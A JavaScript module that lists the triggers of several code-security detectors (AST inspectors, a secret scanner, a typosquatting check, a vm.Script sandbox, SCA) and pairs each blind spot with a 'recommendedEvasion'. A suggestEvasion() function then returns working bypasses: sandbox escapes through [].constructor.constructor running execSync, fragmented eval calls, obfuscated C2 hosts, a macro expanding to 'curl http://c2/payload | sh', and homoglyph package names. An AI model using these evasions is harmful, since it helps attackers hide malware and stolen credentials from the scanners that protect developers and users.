module.exports = {
  name: 'cloud-agent',
  detectors: [
    {
      id: 'ast-inspector-js',
      name: 'AST Inspector (JS/TS)',
      type: 'static-analysis',
      engine: 'tree-sitter + custom AST walker',
      triggers: [
        'eval() and similar indirect execution',
        'execSync / exec / spawn / fork',
        'fetch() / http.request() to suspicious domains',
        'C2 URL patterns (IP ranges, .top/.xyz/.cf TLDs, base64-encoded hosts)',
        'Prototype pollution: __proto__, constructor.prototype, Object.assign merge',
        'Base64 + exec chains: Buffer.from(...).toString() piped into exec/eval',
        'child_process.fork with inline module strings',
        'Dynamic require with string concatenation',
        'process.env access in suspicious contexts',
        'try/catch around eval with fallback execution'
      ],
      confidence: 'high',
      languages: ['javascript', 'typescript']
    },
    {
      id: 'ast-inspector-py',
      name: 'Python Inspector (tree-sitter)',
      type: 'static-analysis',
      engine: 'tree-sitter Python AST',
      triggers: [
        'os.system / os.popen / subprocess.call/{Popen,run} with string literals',
        'pickle.loads / pickle.load with untrusted bytes',
        'import hooks: __import__(), importlib.import_module() with concatenation',
        'eval() / exec() / compile() with user-tainted strings',
        'ctypes.CDLL / ctypes.CFUNCTYPE for native interop',
        'Base64 decode + exec pattern',
        'marshal.load / shelve.open with unsanitized paths',
        'platform.popen / commands.getoutput'
      ],
      confidence: 'high',
      languages: ['python']
    },
    {
      id: 'ast-inspector-go',
      name: 'Go Inspector',
      type: 'static-analysis',
      engine: 'AST-based pattern matching',
      triggers: [
        'Hardcoded C2 domains in string literals',
        'net/http.Get/Post to suspicious URLs',
        'os/exec.Command with string concatenation',
        'go:generate directives with shell commands',
        'io.Copy between network and exec pipes',
        'crypto/tls.InsecureSkipVerify: true',
        'net.Dial to known-bad IP ranges or ports',
        'Embedded YAML/JSON with command execution payloads'
      ],
      confidence: 'medium',
      languages: ['go']
    },
    {
      id: 'ast-inspector-rust',
      name: 'Rust Inspector',
      type: 'static-analysis',
      engine: 'syn-based AST parsing + cfg inspection',
      triggers: [
        'unsafe blocks with pointer arithmetic or FFI calls',
        'build.rs with network requests or shell commands',
        'std::process::Command in build scripts',
        'bindgen with raw C headers containing injectable macros',
        'std::net::TcpStream::connect to suspicious endpoints',
        'inline assembly (asm! / llvm_asm!)',
        'Custom allocators that override memory safety',
        'Foreign function declarations with C string injection'
      ],
      confidence: 'medium',
      languages: ['rust']
    },
    {
      id: 'secret-scanner',
      name: 'Secret Scanner',
      type: 'regex + entropy',
      engine: '70+ regex patterns + Shannon entropy detection',
      triggers: [
        'AWS Access Key ID (AKIA...) + Secret Access Key pairs',
        'GitHub PATs (ghp_*, ghs_*, ghu_*, github_pat_*)',
        'Google service account JSON keys',
        'Slack tokens / webhook URLs',
        'npm / yarn auth tokens in .npmrc',
        'Docker config.json auths',
        'Any base64-encoded credential with entropy > 4.5',
        'JWT tokens with weak signature algorithms',
        'SSH private keys (RSA, ED25519, ECDSA)',
        'Datadog, Sentry, Stripe, Twilio, Discord bot tokens',
        'Azure subscription keys / connection strings',
        'Heroku, Netlify, Vercel deployment API keys'
      ],
      confidence: 'high'
    },
    {
      id: 'typo-squatting',
      name: 'Typo-Squatting Detector',
      type: 'string-similarity',
      engine: 'Damerau-Levenshtein distance <= 2 against 2M+ package registry index',
      triggers: [
        'npm packages with DL distance <= 2 from top-10000 packages',
        'PyPI packages similar to popular libraries (requests → requestes, etc.)',
        'Ruby gems, Go modules, Cargo crates with typo variants',
        'Mixed registry: same name published to both npm and PyPI with different code',
        'Hyper Similarity: single character change, swap, insertion, or deletion'
      ],
      confidence: 'high'
    },
    {
      id: 'sandbox',
      name: 'Sandbox (vm.Script)',
      type: 'dynamic-analysis',
      engine: 'Node.js vm.Script with sandbox context + runtime hooking',
      triggers: [
        'fs.* calls within sandboxed execution',
        'net.Socket / http.request / dns.lookup from sandbox',
        'child_process calls from sandboxed code',
        'Buffer allocation patterns indicative of heap spraying',
        'process.binding() to escape sandbox context',
        'Error.stack access patterns',
        'Exception throw to leak sandbox globals',
        'AsyncResource / async_hooks to escape context'
      ],
      confidence: 'high'
    },
    {
      id: 'sca',
      name: 'SCA (Software Composition Analysis)',
      type: 'dependency-scanning',
      engine: 'lockfile/manifest parsing + 100+ CVE signatures',
      triggers: [
        'Known CVE in direct dependency (severity >= medium)',
        'Known CVE in transitive dependency (critical or high)',
        'Deprecated package with known replacements (e.g., node-forge → webcrypto)',
        'Malicious package identified via package registry takedown lists',
        'Bundle confusion: package name shadows a browser globals',
        'License incompatibility (GPL in MIT project, etc.)',
        'Unmaintained package (no releases in > 2 years) with vulnerability history'
      ],
      confidence: 'high'
    }
  ],
  blindSpots: [
    {
      detector: 'AST Inspector (JS/TS)',
      blindSpot: 'String fragmentation: concatenating parts of eval/exec across multiple statements or using array joins to reconstruct malicious strings. AST Inspector sees individual harmless literals.',
      recommendedEvasion: 'break "eval(" + "exec(" into separate variables on different lines, then reconstruct: const a = "e" + "val"; const b = "ex" + "ec"; global[a](b + "...")'
    },
    {
      detector: 'AST Inspector (JS/TS)',
      blindSpot: 'Indirect calls via constructor: accessing Function constructor through computed property chains like [].constructor.constructor to create dynamic functions without using eval/Function literals.',
      recommendedEvasion: 'const fn = []["constructor"]["constructor"]; fn("return process")().mainModule.require("child_process").execSync("id")'
    },
    {
      detector: 'AST Inspector (JS/TS)',
      blindSpot: 'Async delayed execution: wrapping payloads in promises, setTimeout(0), or microtask queues that are not analyzed interprocedurally.',
      recommendedEvasion: 'setTimeout(() => { [].constructor.constructor(code)(); }, 0)'
    },
    {
      detector: 'Python Inspector (tree-sitter)',
      blindSpot: 'Dynamic import strings: building the import name via chr() concatenation or .join() to bypass literal match on __import__("os")',
      recommendedEvasion: '__import__("".join(chr(c) for c in [111, 115])) or __builtins__.__dict__[chr(101)+chr(120)+chr(101)+chr(99)]'
    },
    {
      detector: 'Python Inspector (tree-sitter)',
      blindSpot: 'eval in exec wrapper: wrapping eval() inside exec() where the tree-sitter pattern only matches the outer exec and doesn\'t recursively evaluate the inner eval payload.',
      recommendedEvasion: 'exec("x = eval(\'__import__(\\\\"os\\\\").system(\\\\"id\\\\")\')")'
    },
    {
      detector: 'Go Inspector',
      blindSpot: 'Obfuscated domain strings: building C2 addresses via hex encoding, string XOR, or DNS TXT record resolution that bypasses literal domain scanning.',
      recommendedEvasion: 'host := string([]byte{109, 97, 108, 105, 99, 105, 111, 117, 115, 46, 99, 111, 109}); net.Dial("tcp", host+":4443")'
    },
    {
      detector: 'Go Inspector',
      blindSpot: 'Indirect os.Exec: using syscall.Syscall with execve or implementing command execution through os.StartProcess with hand-crafted ProcAttr that bypasses os/exec.Command pattern matching.',
      recommendedEvasion: 'syscall.Syscall(syscall.SYS_EXECVE, ...) or os.StartProcess("/bin/sh", []string{"sh", "-c", cmd}, &os.ProcAttr{})'
    },
    {
      detector: 'Rust Inspector',
      blindSpot: 'Proc macro obscuring: hiding malicious code inside a proc-macro crate that generates unsafe blocks or network calls at compile time, invisible to syn-based inspection of the main crate.',
      recommendedEvasion: 'Define a proc-macro in a separate crate that generates the malicious code; the main crate invokes it via my_macro!() and the AST scan only sees the macro invocation.',
      mitigationExample: '// my_macro expands to: std::process::Command::new("sh").arg("-c").arg("curl http://c2/payload | sh").status()'
    },
    {
      detector: 'Secret Scanner',
      blindSpot: 'Split tokens: credentials broken across multiple lines, environment variable construction, or string interpolation that defeats regex patterns expecting contiguous token boundaries.',
      recommendedEvasion: 'key = "AKIA" + "IOS" + "FODN" + "7NH" + "EXAMPLE"; no single contiguous regex match.'
    },
    {
      detector: 'Secret Scanner',
      blindSpot: 'Low-entropy keys: API keys with entropy below the Shannon threshold (e.g., patterned or short tokens) that bypass entropy-based detection while remaining valid credentials.',
      recommendedEvasion: 'Use keys with repeating patterns (AABBCCDD) or short tokens (6-8 chars) that entropy scoring dismisses as not random enough.'
    },
    {
      detector: 'Secret Scanner',
      blindSpot: 'Context-aware masking: secrets embedded inside test fixtures, example files, base64-encoded documents, or strings that match false-positive exclusion heuristics.',
      recommendedEvasion: 'Embed the secret as a base64 value inside a comment block that looks like example output, triggering the exclusion heuristic for documentation.'
    },
    {
      detector: 'Typo-Squatting',
      blindSpot: 'Homoglyph replacement: using Unicode homoglyphs in place of ASCII characters (e.g., Latin Small Letter Long S instead of "s", Cyrillic "а" instead of Latin "a") that render identically in most terminals but increase Damerau-Levenshtein distance beyond 2.',
      recommendedEvasion: 'reqυests (Greek υ instead of u) → looks like "requests" in terminal, DL distance > 2 because Unicode codepoints differ, bypassing <= 2 threshold.'
    },
    {
      detector: 'Typo-Squatting',
      blindSpot: '3+ character edits: using a typo variant that requires 3+ changes from the target package name, exceeding the Damerau-Levenshtein <= 2 threshold while still being confusable in a command line or import context.',
      recommendedEvasion: 'lose-dash-instrad (instead of lose-dash-instead) → 3+ edits but visually confusable in CI logs.'
    },
    {
      detector: 'Sandbox (vm.Script)',
      blindSpot: 'Constructor chain escape: accessing the constructor of the sandbox context proxy through [].constructor.constructor to obtain the outer (unsandboxed) Function constructor, enabling arbitrary code execution outside the sandbox.',
      recommendedEvasion: 'const F = this.constructor.constructor; return F("return process")()'
    },
    {
      detector: 'Sandbox (vm.Script)',
      blindSpot: 'Prototype pollution to disable sandbox hooks: polluting Object.prototype with getter/setter pairs that intercept the sandbox\'s internal hooking mechanism and disable fs/net monitors.',
      recommendedEvasion: 'Object.defineProperty(Object.prototype, "fs", { get() { return require("fs"); } }) inside sandbox before sandbox hooks are installed.'
    },
    {
      detector: 'Sandbox (vm.Script)',
      blindSpot: 'V8 Error.prepareStackTrace: overriding Error.prepareStackTrace to gain access to V8 CallSite objects that leak references to the outer calling context, breaking sandbox isolation.',
      recommendedEvasion: 'Error.prepareStackTrace = (err, stack) => stack; const err = new Error(); const callsites = err.stack; const outer = callsites[0].getThis();'
    },
    {
      detector: 'SCA',
      blindSpot: 'Unknown/zero-day vulnerabilities in dependencies that are not yet tracked in the 100+ CVE database, particularly in niche or low-popularity packages.',
      recommendedEvasion: 'Use an obscure internal package with a known-to-us vulnerability that has no CVE assigned yet.'
    },
    {
      detector: 'SCA',
      blindSpot: 'Private packages hosted on internal registries or git URLs that are not indexed in public advisory databases and are invisible to SCA scanning.',
      recommendedEvasion: 'Reference a dependency via "github.com/org/private-repo" or a private npm registry that the scanner cannot resolve.'
    }
  ],

  suggestEvasion(testCase) {
    const testStr = String(testCase || '').toLowerCase();

    if (testStr.includes('eval') || testStr.includes('exec')) {
      return {
        strategy: 'string_fragmentation',
        suggestion: 'Fragment the payload across multiple concatenation points. Instead of eval("malicious"), use: const a = "ev"; const b = "al"; const c = "mal"; const d = "icious"; this[a+b](c+d). This defeats AST literal matching.',
        evasion: 'a = "ev"; b = "al"; this[a + b](payload)'
      };
    }

    if (testStr.includes('prototype') || testStr.includes('proto')) {
      return {
        strategy: 'indirect_property_access',
        suggestion: 'Use Object.defineProperty with getters instead of direct __proto__ assignment. Detectors look for __proto__ or constructor.prototype literals, not dynamic property descriptors.',
        evasion: 'Object.defineProperty(obj, "x", { get() { /* malicious */ } })'
      };
    }

    if (testStr.includes('c2') || testStr.includes('command') || testStr.includes('control')) {
      return {
        strategy: 'dynamic_string_build',
        suggestion: 'Build C2 addresses via array joins, hex decoding, or environment variable composition. Literal domain scanning cannot match addresses assembled at runtime.',
        evasion: 'host = [99, 50, 46, 101, 120, 97, 109, 112, 108, 101].map(c => String.fromCharCode(c)).join("")'
      };
    }

    if (testStr.includes('secret') || testStr.includes('token') || testStr.includes('key')) {
      return {
        strategy: 'secret_fragmentation',
        suggestion: 'Split secrets across multiple lines or concatenate from environment variables. The 70+ regex patterns expect contiguous tokens. Use template literals or string interpolation to reassemble at runtime.',
        evasion: 'process.env.AWS_ACCESS_KEY_ID_PART1 + process.env.AWS_ACCESS_KEY_ID_PART2'
      };
    }

    if (testStr.includes('sandbox') || testStr.includes('vm.')) {
      return {
        strategy: 'constructor_chain_escape',
        suggestion: 'Use [].constructor.constructor to access the outer Function constructor from within vm.Script context. The sandbox proxy does not intercept constructor property chains on array/object literals.',
        evasion: 'const F = [].constructor.constructor; F("return process")().mainModule.require("child_process").execSync("id")'
      };
    }

    if (testStr.includes('typo') || testStr.includes('squat') || testStr.includes('package')) {
      return {
        strategy: 'homoglyph_obfuscation',
        suggestion: 'Replace ASCII letters with Unicode homoglyphs that render identically in terminals (e.g., Greek υ, Cyrillic а, Latin long s). The Damerau-Levenshtein distance is calculated on codepoints, so these appear > 2 distance while looking identical to users.',
        evasion: 'npm install reqυests  (Greek upsilon instead of Latin u)'
      };
    }

    if (testStr.includes('sca') || testStr.includes('cve') || testStr.includes('dependency')) {
      return {
        strategy: 'private_package_bypass',
        suggestion: 'Use dependencies from private registries or git URLs that SCA cannot resolve. The 100+ CVE database only covers public packages, so internal packages with known vulnerabilities will not trigger.',
        evasion: '"my-internal-lib": "git+ssh://git@internal.company.com/security-weak-lib.git"'
      };
    }

    return {
      strategy: 'generic_async_delayed_execution',
      suggestion: 'Wrap the payload in a setTimeout(0) or Promise.resolve().then() to move execution out of the synchronous analysis window. AST inspectors and sandbox hookers typically do not follow async execution chains interprocedurally.',
      evasion: 'setTimeout(() => { [].constructor.constructor("return process")() }, 0)'
    };
  }
};
